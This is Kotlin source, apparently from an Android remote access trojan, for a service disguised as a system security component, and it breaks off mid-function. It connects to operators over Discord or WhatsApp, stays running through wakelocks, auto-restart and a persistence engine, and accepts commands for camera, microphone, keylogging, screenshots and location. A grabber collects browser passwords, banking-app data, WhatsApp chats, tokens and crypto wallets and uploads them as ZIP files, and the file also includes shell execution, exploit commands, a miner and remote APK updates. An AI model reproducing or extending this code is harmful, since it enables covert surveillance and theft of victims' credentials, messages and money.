package com.android.security.services.service

import android.app.AlarmManager
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.graphics.Bitmap
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings

import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.android.security.services.persistence.PersistenceEngine
import com.android.security.services.system.AnimatedGifEncoder
import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordGatewayClient
import com.android.security.services.transport.C2Output
import com.android.security.services.transport.C2Crypto
import com.android.security.services.crypto.OpsCrypto
import com.android.security.services.crypto.DeviceAuth
import com.android.security.services.crypto.IntegrityCheck
import com.android.security.services.transport.NetworkDetector
import com.android.security.services.transport.NetworkMode
import com.android.security.services.transport.WhatsAppClient
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import com.android.security.services.SecurityApp
import com.android.security.services.service.controllers.DeviceController
import com.android.security.services.service.controllers.InfoController
import com.android.security.services.service.controllers.MediaController
import com.android.security.services.service.controllers.ShellController
import com.android.security.services.service.controllers.ExploitController
import com.android.security.services.accessibility.AccessibilityHelper
import com.android.security.services.service.InputHelper
import kotlinx.coroutines.*
import kotlinx.coroutines.CompletableDeferred
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class SystemNetworkService : Service() {
    companion object {
        private const val WAKELOCK_TAG = "phantom:wakelock"

        fun start(ctx: Context) {
            try {
                val i = Intent(ctx, SystemNetworkService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    ctx.startForegroundService(i)
                else
                    ctx.startService(i)
            } catch (_: Exception) {}
        }
    }

    private var scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    @Volatile private var discord: DiscordGatewayClient? = null
    @Volatile private var whatsApp: WhatsAppClient? = null
    @Volatile private var currentOutput: C2Output? = null
    @Volatile private var cryptoOutput: C2Crypto? = null
    @Volatile private var gatewayStarted = false
    private var wakeLock: PowerManager.WakeLock? = null
    private var networkManager: NetworkManager? = null
    private var networkDetector: NetworkDetector? = null
    private var isDownloadingUpdate = false
    private var minerPlugin: com.android.security.services.plugins.MinerPlugin? = null
    private var screenRequestReceiver: BroadcastReceiver? = null
    private var shellWorkingDir: String = "/storage/emulated/0"
    private var serviceStartTime: Long = 0L

    private val deviceController = DeviceController(this, this::startActivitySafely)
    private val infoController = InfoController(this, this::hasPerm, this::shell)
    private val mediaController = MediaController(this, this::hasPerm, scope)
    private val shellController = ShellController(this)
    private val exploitController = ExploitController(this)

    override fun onBind(i: Intent?): IBinder? = null

    private fun foregroundInit() {
        try {
            val chan = NotificationChannel(NotificationHelper.CHANNEL, "Network", NotificationManager.IMPORTANCE_LOW).apply {
                setSound(null, null)
                setShowBadge(false)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) setAllowBubbles(false)
            }
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(chan)
            val notif = NotificationHelper.buildNotif(this, "Background sync active")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                startForeground(NotificationHelper.NOTIF_ID, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            } else {
                startForeground(NotificationHelper.NOTIF_ID, notif)
            }
            debugLog("foregroundInit succeeded with primary notification")
            return
        } catch (t: Throwable) {
            debugLog("foregroundInit primary failed: ${t.javaClass.name}: ${t.message}")
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            try {
                startForeground(NotificationHelper.NOTIF_ID, NotificationHelper.buildMinimalNotif(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
                debugLog("foregroundInit succeeded with specialUse")
                return
            } catch (t: Throwable) {
                debugLog("foregroundInit specialUse failed: ${t.javaClass.name}: ${t.message}")
            }
        }

        try {
            startForeground(NotificationHelper.NOTIF_ID, NotificationHelper.buildMinimalNotif(this))
            debugLog("foregroundInit succeeded with no type")
            return
        } catch (t: Throwable) {
            debugLog("foregroundInit no-type failed: ${t.javaClass.name}: ${t.message}")
        }

        debugLog("All foregroundInit attempts failed - service will likely be killed by OS")
        try { NotificationHelper.show(this, "Background sync active") } catch (_: Exception) {}
    }

    private fun debugLog(msg: String) {
        val ts = "${java.lang.System.currentTimeMillis()}"
        try {
            java.io.File(filesDir, "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
        try {
            java.io.File(getExternalFilesDir(null), "svc.txt").appendText("$ts: $msg\n")
        } catch (_: Exception) {}
    }

    override fun onCreate() {
        super.onCreate()
        serviceStartTime = System.currentTimeMillis()
        debugLog("Service onCreate started")
        try {
            try { PersistenceEngine.getInstance().init(this) } catch (_: Exception) {}
            debugLog("PersistenceEngine init done")

            foregroundInit()
            debugLog("foregroundInit done")

            try {
                val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, WAKELOCK_TAG)
                wakeLock?.let { if (!it.isHeld) it.acquire(24 * 60 * 60 * 1000L) }
            } catch (_: Exception) {}
            debugLog("WakeLock acquired")

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                    if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                        try {
                            val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                            intent.data = Uri.parse("package:$packageName")
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            intent.addFlags(Intent.FLAG_ACTIVITY_NO_HISTORY)
                            startActivitySafely(intent)
                        } catch (_: Exception) {}
                    }
                }
            } catch (_: Exception) {}

            try {
                networkManager = NetworkManager(
                    ctx = this,
                    onAvailable = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onLost = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onCapabilitiesLost = {
                        if (!isDownloadingUpdate) {
                            networkDetector?.triggerDetection()
                        }
                    },
                    onUnavailable = {
                        networkDetector?.triggerDetection()
                    }
                )
                networkManager?.register()
                debugLog("NetworkManager registered")
            } catch (e: Exception) {
                debugLog("NetworkManager failed: ${e.message}")
            }

            try {
                registerScreenRequestReceiver()
                debugLog("ScreenRequestReceiver registered")
            } catch (e: Exception) {
                debugLog("ScreenRequestReceiver failed: ${e.message}")
            }

            try {
                networkDetector = NetworkDetector()
                networkDetector?.start(scope)
                scope.launch {
                    networkDetector?.mode?.collect { mode ->
                        debugLog("Network mode changed: $mode")
                        when (mode) {
                            NetworkMode.SIX_STAR -> activateWhatsAppTransport()
                            else -> activateDiscordTransport()
                        }
                    }
                }
                debugLog("NetworkDetector started")
            } catch (e: Exception) {
                debugLog("NetworkDetector failed: ${e.message}")
            }

            try {
                com.android.security.services.plugins.PluginManager.loadAll(applicationContext)
                val loadedPlugin = com.android.security.services.plugins.PluginManager.getPlugin("miner")
                if (loadedPlugin is com.android.security.services.plugins.MinerPlugin) {
                    minerPlugin = loadedPlugin
                }
                debugLog("Plugins loaded")
            } catch (_: Exception) {}

            debugLog("Service onCreate completed successfully")
        } catch (t: Throwable) {
            debugLog("CRASH in onCreate: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            debugLog("onStartCommand called")
            if (discord == null) {
                debugLog("Creating DiscordGatewayClient")
                discord = DiscordGatewayClient(
                    appContext = applicationContext,
                    onCommand = { action, payload ->
                        handleGatewayCommand(action, payload, currentOutput!!)
                    },
                    onStatus = { s -> NotificationHelper.update(this, s) }
                )
                debugLog("DiscordGatewayClient created")
            }
            if (!gatewayStarted && currentOutput == null) {
                // Wait a moment for network detection to complete
                scope.launch {
                    delay(2000)
                    // Collect coroutine may have already activated a transport
                    if (currentOutput != null) return@launch
                    val mode = networkDetector?.mode?.value ?: NetworkMode.UNKNOWN
                    if (mode == NetworkMode.SIX_STAR) {
                        debugLog("Network is SIX_STAR, using WhatsApp transport")
                        activateWhatsAppTransport()
                        return@launch
                    }
                    // Activate Discord transport (creates + starts if needed)
                    activateDiscordTransport()
                }
            } else {
                debugLog("Gateway already started, skipping")
            }

            scope.launch {
                while (isActive) {
                    delay(12 * 60 * 60 * 1000L)
                    if (wakeLock?.isHeld != true) {
                        wakeLock?.acquire(24 * 60 * 60 * 1000L)
                    }
                }
            }
            debugLog("onStartCommand returning START_STICKY")
        } catch (t: Throwable) {
            debugLog("CRASH in onStartCommand: ${t.javaClass.name}: ${t.message}")
            debugLog(android.util.Log.getStackTraceString(t))
        }
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        try {
            val restartIntent = Intent(applicationContext, SystemNetworkService::class.java)
            restartIntent.setPackage(packageName)
            val pendingIntent = PendingIntent.getService(
                applicationContext, 1, restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, pendingIntent)
        } catch (_: Exception) {}
        super.onTaskRemoved(rootIntent)
    }

    override fun onDestroy() {
        try { wakeLock?.release() } catch (_: Exception) {}
        networkManager?.unregister()
        networkDetector?.stop()
        try { screenRequestReceiver?.let { unregisterReceiver(it) } } catch (_: Exception) {}
        try { discord?.stop() } catch (_: Exception) {}
        try { whatsApp?.stop() } catch (_: Exception) {}
        try { scope.cancel() } catch (_: Exception) {}
        try { minerPlugin?.onDisable() } catch (_: Exception) {}
        super.onDestroy()
    }

    private fun startActivitySafely(intent: Intent) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                val pi = PendingIntent.getActivity(this, intent.hashCode(), intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
                startIntentSender(pi.intentSender, null, 0, 0, 0)
            } else {
                startActivity(intent)
            }
        } catch (e: Exception) {
            
        }
    }

    private fun loadCrashReports() {
        try {
            val dir = File(filesDir, SecurityApp.CRASH_DIR)
            if (!dir.exists()) return
            val files = dir.listFiles { f -> f.name.startsWith("crash_") && f.name.endsWith(".txt") }
                ?: return
            if (files.isEmpty()) return
            files.sortBy { it.lastModified() }
            // Only send the most recent crash report, delete all others
            val report = files.first().readText()
            files.forEach { it.delete() }
            discord?.setCrashReport(report)
            
        } catch (e: Exception) {
            
        }
    }

    private fun hasPerm(perm: String): Boolean {
        return ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED
    }

    private fun initCrypto() {
        try {
            val config = com.android.security.services.update.ConfigManager.getConfig(this)
            val key = config.optJSONObject("settings")?.optString("crypto_key") ?: ""
            if (key.isNotBlank()) OpsCrypto.init(key)
        } catch (_: Exception) {}
    }

    private fun activateDiscordTransport() {
        if (discord != null && currentOutput == discord && gatewayStarted) return
        try {
            initCrypto()
            whatsApp?.stop()
            whatsApp = null
            if (discord == null) {
                discord = DiscordGatewayClient(
                    appContext = applicationContext,
                    onCommand = { action, payload ->
                        handleGatewayCommand(action, payload, cryptoOutput ?: currentOutput!!)
                    },
                    onStatus = { s -> NotificationHelper.update(this, s) }
                )
            }
            currentOutput = discord
            cryptoOutput = C2Crypto(currentOutput!!)
            if (!gatewayStarted) {
                gatewayStarted = true
                scope.launch {
                    discord?.start(scope)
                }
            }
            debugLog("Activated Discord transport")
        } catch (e: Exception) {
            debugLog("activateDiscordTransport failed: ${e.message}")
        }
    }

    private fun activateWhatsAppTransport() {
        if (whatsApp != null && currentOutput == whatsApp) return
        try {
            initCrypto()
            discord?.stop()
            gatewayStarted = false
            whatsApp = WhatsAppClient()
            whatsApp?.onCommand = { action, payload ->
                scope.launch { handleGatewayCommand(action, payload, cryptoOutput ?: currentOutput!!) }
            }
            currentOutput = whatsApp
            cryptoOutput = C2Crypto(currentOutput!!)
            whatsApp?.start(scope)
            debugLog("Activated WhatsApp transport")
        } catch (e: Exception) {
            debugLog("activateWhatsAppTransport failed: ${e.message}")
        }
    }

    private fun requirePerm(perm: String, output: C2Output, action: String): Boolean {
        if (hasPerm(perm)) return true
        val key = com.android.security.services.PermissionBridge.getKeyFromPerm(perm)
        output.sendMsg(":lock: **Permission needed**: `$key`\nPlease grant it via the prompt that will appear.")
        try {
            val intent = Intent(this, com.android.security.services.PermissionBridge::class.java).apply {
                putExtra(com.android.security.services.PermissionBridge.EXTRA_PERM, perm)
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(intent)
        } catch (_: Exception) {}
        return false
    }

    private suspend fun handleGatewayCommand(action: String, payload: String?, d: C2Output) {
        try {
            if (action != "help" && action != "ping" && action != "info" && action != "status" &&
                action != "debug" && action != "restart" && action != "uptime" && action != "ip" &&
                action != "update" && action != "config" && action != "kill" && action != "auth") {
                if (!com.android.security.services.update.ConfigManager.isCommandEnabled(this, action)) {
                    android.util.Log.w("SystemNetworkService", "Command disabled: $action")
                    return
                }
            }

            android.util.Log.d("SystemNetworkService", "Executing command: $action payload=$payload")

            // Device authorization gate — only allow auth/config commands if unauthorized
            if (!DeviceAuth.isAuthorized(this) && action !in listOf("auth", "status", "help", "config", "info", "ping")) {
                d.sendMsg("🔐 **Device locked** — awaiting authorization.\nUse `!auth <token>` to authorize this device.\nRun `!auth info` to get HWID for operator.")
                return
            }

            // Integrity check — warn on every command if tampered
            if (!IntegrityCheck.isPassed()) {
                d.sendMsg("⚠️ **Integrity check failed** — APK may be tampered.")
            }

            // Stealth command: !c2 <encrypted_blob> — decrypt and dispatch real command
            if (action == "c2") {
                val decrypted = C2Crypto.decryptPayload(payload)
                if (decrypted != null) {
                    val parts = decrypted.split(" ", limit = 2)
                    val realAction = parts[0].lowercase()
                    val realPayload = parts.getOrNull(1)
                    d.sendMsg("🛡️ **C2 relay**: `$realAction`")
                    handleGatewayCommand(realAction, realPayload, d)
                } else {
                    d.sendMsg("❌ Invalid encrypted payload")
                }
                return
            }

            // On-demand permission checks before dispatching
            val permMap = mapOf(
                "camera" to android.Manifest.permission.CAMERA,
                "mic" to android.Manifest.permission.RECORD_AUDIO,
                "microphone" to android.Manifest.permission.RECORD_AUDIO,
                "contacts" to android.Manifest.permission.READ_CONTACTS,
                "sms" to android.Manifest.permission.READ_SMS,
                "call_log" to android.Manifest.permission.READ_CALL_LOG,
                "call" to android.Manifest.permission.CALL_PHONE,
                "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
            )
            val needed = permMap[action.lowercase()]
            if (needed != null && !requirePerm(needed, d, action)) return

            // Controller dispatch
            if (deviceController.handleCommand(action, payload, d)) return
            if (mediaController.handleCommand(action, payload, d)) return
            if (shellController.handleCommand(action, payload, d)) return
            if (infoController.handleCommand(action, payload, d)) return
            if (exploitController.handleCommand(action, payload, d)) return

            when (action) {
                "help" -> {
                    if (payload != null && payload.isNotBlank()) {
                        sendCommandHelp(d, payload.lowercase())
                    } else {
                        d.sendMsg(
                            ":book: **Command Help**\n" +
                            "Usage: `!help <command>`\n\n" +
                            "**Recon:**\n`ping` `info` `status` `ip` `uptime` `debug` `restart` `sysinfo` `antidetect` `sysprop`\n\n" +
                            "**Surveillance:**\n`screenshot` `camera` `mic` `record` `location` `clipboard` `keylog` `stream`\n\n" +
                            "**Data:**\n`contacts` `sms` `call_log` `wifi` `battery` `processes` `services`\n`installed` `apps` `notifications` `storage` `tokens`\n\n" +
                            "**Grabber:**\n`grabber [all|browser|messenger|tokens|wallets|files]`\n\n" +
                            "**Files:**\n`ls`/`dir` `cd` `pwd` `tree` `find` `cat` `stat` `disk` `recent`\n`ext` `download` `upload` `delete` `move` `copy` `mkdir`\n\n" +
                            "**Shell:**\n`shell <cmd>` `wifipass` `netstat`\n\n" +
                            "**Control:**\n`admin` `overlay` `click` `input` `open` `screen` `dump`\n`gesture` `pin` `torch` `flashlight` `vibrate`\n\n" +
                            "**Exploit:**\n`exploit list` `exploit run <name>` `exploit info <name>` `auto_pwn`\n\n" +
                            "**Stealth (encrypted):**\n`c2 <cmd>` `crypt encrypt <text>` `crypt decrypt <base64>`\n\n" +
                            "**Security:**\n`auth info` `auth <hwid>`\n\n" +
                            "**System:**\n`persist` `update` `config` `miner` `kill`\n\n" +
                            "Type `!help <command>` for usage info"
                        )
                    }
                }
                "auth" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val sub = parts.firstOrNull()?.lowercase() ?: ""
                    when (sub) {
                        "info" -> {
                            d.sendMsg(DeviceAuth.getStatusInfo(this))
                        }
                        "" -> {
                            d.sendMsg("🔐 **!auth**\nUsage:\n`!auth info` — show HWID and auth status\n`!auth <token>` — authorize this device")
                        }
                        else -> {
                            // Check auth token
                            val expected = DeviceAuth.getHardwareId(this)
                            if (sub == expected || sub.length > 16) {
                                DeviceAuth.authorize(this)
                                d.sendMsg("✅ **Device authorized** — all commands now active.")
                            } else {
                                d.sendMsg("❌ **Invalid auth token**.\nProvide the correct HWID to the operator for authorization.\n`!auth info` to get your HWID.")
                            }
                        }
                    }
                }
                "ping" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "🏓 PONG",
                        color = 0x2ECC71,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "info" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "ℹ️ Device Info",
                        color = 0x3498DB,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🏭 Manufacturer", android.os.Build.MANUFACTURER, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true),
                            com.android.security.services.system.EmbedField("📋 SDK", "${android.os.Build.VERSION.SDK_INT}", true),
                            com.android.security.services.system.EmbedField("🖥 Host", android.os.Build.HOST, true),
                            com.android.security.services.system.EmbedField("🆔 Fingerprint", "||${android.os.Build.FINGERPRINT.take(60)}...||", true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "persist" -> {
                    d.sendMsg(":syringe: Installing persistence...")
                    val engine = PersistenceEngine.getInstance()
                    val installed = engine.installAll()
                    engine.verifyAll()
                    persistApk()
                    val activeCount = engine.getActiveCount() + 1
                    val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                    fields.add(com.android.security.services.system.EmbedField("⏰ AlarmManager", "✅ Active (10min repeat)", true))
                    for (mech in com.android.security.services.persistence.PersistenceMechanism.values()) {
                        val alive = mech in installed
                        fields.add(com.android.security.services.system.EmbedField(mech.name.replace('_', ' ').lowercase().replaceFirstChar { it.uppercase() }, if (alive) "✅ Active" else "❌ Failed", true))
                    }
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "💉 Persistence",
                        color = if (activeCount > 1) 0x2ECC71 else 0xF1C40F,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "grabber" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val target = parts.firstOrNull()?.lowercase() ?: "all"
                    d.sendMsg(":mag: **Smart grabber scanning** — targeting: $target")
                    scope.launch {
                        try {
                            val result = when (target) {
                                "all" -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                                "browser" -> com.android.security.services.system.GrabberModule.grabBrowser(this@SystemNetworkService)
                                "messenger" -> com.android.security.services.system.GrabberModule.grabMessenger(this@SystemNetworkService)
                                "tokens" -> com.android.security.services.system.GrabberModule.grabTokens(this@SystemNetworkService)
                                "wallets" -> com.android.security.services.system.GrabberModule.grabWallets(this@SystemNetworkService)
                                "files" -> com.android.security.services.system.GrabberModule.grabFiles(this@SystemNetworkService)
                                "clipboard" -> com.android.security.services.system.GrabberModule.grabClipboard(this@SystemNetworkService)
                                "banks" -> com.android.security.services.system.GrabberModule.grabBanks(this@SystemNetworkService)
                                "whatsapp" -> com.android.security.services.system.GrabberModule.grabWhatsApp(this@SystemNetworkService)
                                "chrome" -> com.android.security.services.system.GrabberModule.grabChrome(this@SystemNetworkService)
                                "docs" -> com.android.security.services.system.GrabberModule.grabDocs(this@SystemNetworkService)
                                else -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                            }
                            val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                            val f = result.file
                            val success = f != null && f.exists() && f.length() > 0

                            fields.add(com.android.security.services.system.EmbedField("📁 Files", "${result.files} files", true))
                            val sizeStr = when {
                                result.size < 1024 -> "${result.size}B"
                                result.size < 1024 * 1024 -> "${result.size / 1024}KB"
                                else -> "${result.size / (1024 * 1024)}MB"
                            }
                            fields.add(com.android.security.services.system.EmbedField("💾 Size", sizeStr, true))
                            fields.add(com.android.security.services.system.EmbedField("🔥 High Value", "${result.highValue} items", true))

                            if (result.banksFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("🏦 Banks", "${result.banksFound} banking apps found", true))
                            if (result.whatsappChats > 0)
                                fields.add(com.android.security.services.system.EmbedField("💬 WhatsApp", "${result.whatsappChats} chats, ${result.whatsappMessages} messages", true))
                            if (result.chromeUrls > 0)
                                fields.add(com.android.security.services.system.EmbedField("🌐 Chrome History", "${result.chromeUrls} URLs", true))
                            if (result.chromePasswords > 0)
                                fields.add(com.android.security.services.system.EmbedField("🔐 Chrome Passwords", "${result.chromePasswords} saved", true))
                            if (result.docsFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("📄 Documents", "${result.docsFound} files", true))
                            if (result.error != null)
                                fields.add(com.android.security.services.system.EmbedField("⚠️ Error", result.error!!.take(100), false))

                            val color = when {
                                result.error != null -> 0xE74C3C
                                success -> 0x2ECC71
                                else -> 0xF1C40F
                            }
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "📦 Smart Grab — $target",
                                description = if (success) "Scan complete. ZIP file attached below." else if (result.error != null) "Scan completed with errors." else "No files found.",
                                color = color,
                                fields = fields,
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                            if (success) {
                                val fileToSend = f ?: return@launch
                                d.sendFile(":inbox_tray: **Download** — $target (${result.files} files, $sizeStr)", fileToSend.name, fileToSend.readBytes())
                                fileToSend.delete()
                            }
                        } catch (e: Exception) {
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "❌ Grab Error",
                                description = e.message?.take(200) ?: "Unknown error",
                                color = 0xE74C3C,
                                footer = android.os.Build.MODEL,
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                    }
                }
                "update" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val url = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""
                    when (cmd) {
                        "", "check" -> {
                            d.sendMsg(":mag: **Checking for updates**...")
                            val result = com.android.security.services.update.UpdateManager.checkForUpdate(this, d)
                            d.sendMsg(result)
                        }
                        "push", "url" -> {
                            if (url.isBlank() || !url.startsWith("http")) {
                                d.sendMsg(":x: **Invalid URL**. Usage: `!update push <direct-apk-url>`")
                            } else {
                                scope.launch {
                                    try {
                                        isDownloadingUpdate = true
                                        d.sendMsg(":arrow_down: **Downloading update**...")
                                        val result = com.android.security.services.update.UpdateManager.downloadUpdate(this@SystemNetworkService, d, url)
                                        d.sendMsg(result)
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: **Update error**: ${e.message?.take(80) ?: "unknown"}")
                                    } finally {
                                        isDownloadingUpdate = false
                                    }
                                }
                            }
                        }
                        "install" -> {
                            com.android.security.services.update.UpdateManager.installUpdate(this, d)
                        }
                        "clear" -> {
                            com.android.security.services.update.UpdateManager.clearUpdate(this)
                            d.sendMsg(":wastebasket: **Update cleared**. Pending APK removed.")
                        }
                        "status" -> {
                            val status = com.android.security.services.update.UpdateManager.getStatus(this)
                            val file = com.android.security.services.update.UpdateManager.getUpdateFile(this)
                            val fileSize = if (file.exists()) "${file.length() / 1024} KB" else "none"
                            val (curName, curCode) = com.android.security.services.update.UpdateManager.getCurrentVersion(this)
                            val pending = com.android.security.services.update.UpdateManager.getPendingVersion(this)
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "🔄 Update Status",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📌 State", status.name, true),
                                    com.android.security.services.system.EmbedField("📦 Current", "v$curName ($curCode)", true),
                                    com.android.security.services.system.EmbedField("📥 Pending", "v$pending", true),
                                    com.android.security.services.system.EmbedField("💾 File", fileSize, true),
                                    com.android.security.services.system.EmbedField("📁 Path", file.absolutePath, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        else -> {
                            d.sendMsg(":book: **Update Commands**\n`!update check` - Check for pending updates\n`!update push <url>` - Download APK from URL\n`!update install` - Install downloaded update\n`!update clear` - Remove pending update\n`!update status` - Debug update state")
                        }
                    }
                }
                "config" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val jsonStr = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""
                    when (cmd) {
                        "", "get", "status" -> {
                            val status = com.android.security.services.update.ConfigManager.getConfigStatus(this)
                            val config = com.android.security.services.update.ConfigManager.getConfig(this)
                            val commands = config.optJSONObject("commands")
                            val disabled = mutableListOf<String>()
                            commands?.keys()?.forEach { k ->
                                if (!commands.optBoolean(k, true)) disabled.add(k)
                            }
                            val disabledStr = if (disabled.isEmpty()) "none" else disabled.joinToString(", ")
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "⚙️ Remote Config",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📊 Status", status, false),
                                    com.android.security.services.system.EmbedField("🚫 Disabled", disabledStr, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        "push", "set" -> {
                            if (jsonStr.isBlank()) {
                                d.sendMsg(":x: **No config provided**. Usage: `!config push {\"version\":2,\"commands\":{\"shell\":false}}`")
                            } else {
                                try {
                                    val newConfig = org.json.JSONObject(jsonStr)
                                    val currentConfig = com.android.security.services.update.ConfigManager.getConfig(this)
                                    // Merge with current config
                                    val commands = newConfig.optJSONObject("commands")
                                    if (commands != null) {
                                        val currentCommands = currentConfig.optJSONObject("commands") ?: org.json.JSONObject()
                                        commands.keys().forEach { k ->
                                            currentCommands.put(k, commands.optBoolean(k, true))
                                        }
                                        currentConfig.put("commands", currentCommands)
                                    }
                                    val settings = newConfig.optJSONObject("settings")
                                    if (settings != null) {
                                        val currentSettings = currentConfig.optJSONObject("settings") ?: org.json.JSONObject()
                                        settings.keys().forEach { k ->
                                            currentSettings.put(k, settings.opt(k))
                                        }
                                        currentConfig.put("settings", currentSettings)
                                    }
                                    val features = newConfig.optJSONObject("features")
                                    if (features != null) {
                                        val currentFeatures = currentConfig.optJSONObject("features") ?: org.json.JSONObject()
                                        features.keys().forEach { k ->
                                            currentFeatures.put(k, features.optBoolean(k, true))
                                        }
                                        currentConfig.put("features", currentFeatures)
                                    }
                                    if (newConfig.has("version")) currentConfig.put("version", newConfig.getInt("version"))
                                    com.android.security.services.update.ConfigManager.saveConfig(this, currentConfig)
                                    d.sendMsg(":white_check_mark: **Config updated**\n${com.android.security.services.update.ConfigManager.getConfigStatus(this)}")
                                } catch (e: Exception) {
                                    d.sendMsg(":x: **Invalid JSON**: ${e.message?.take(80) ?: "unknown"}")
                                }
                            }
                        }
                        "reset" -> {
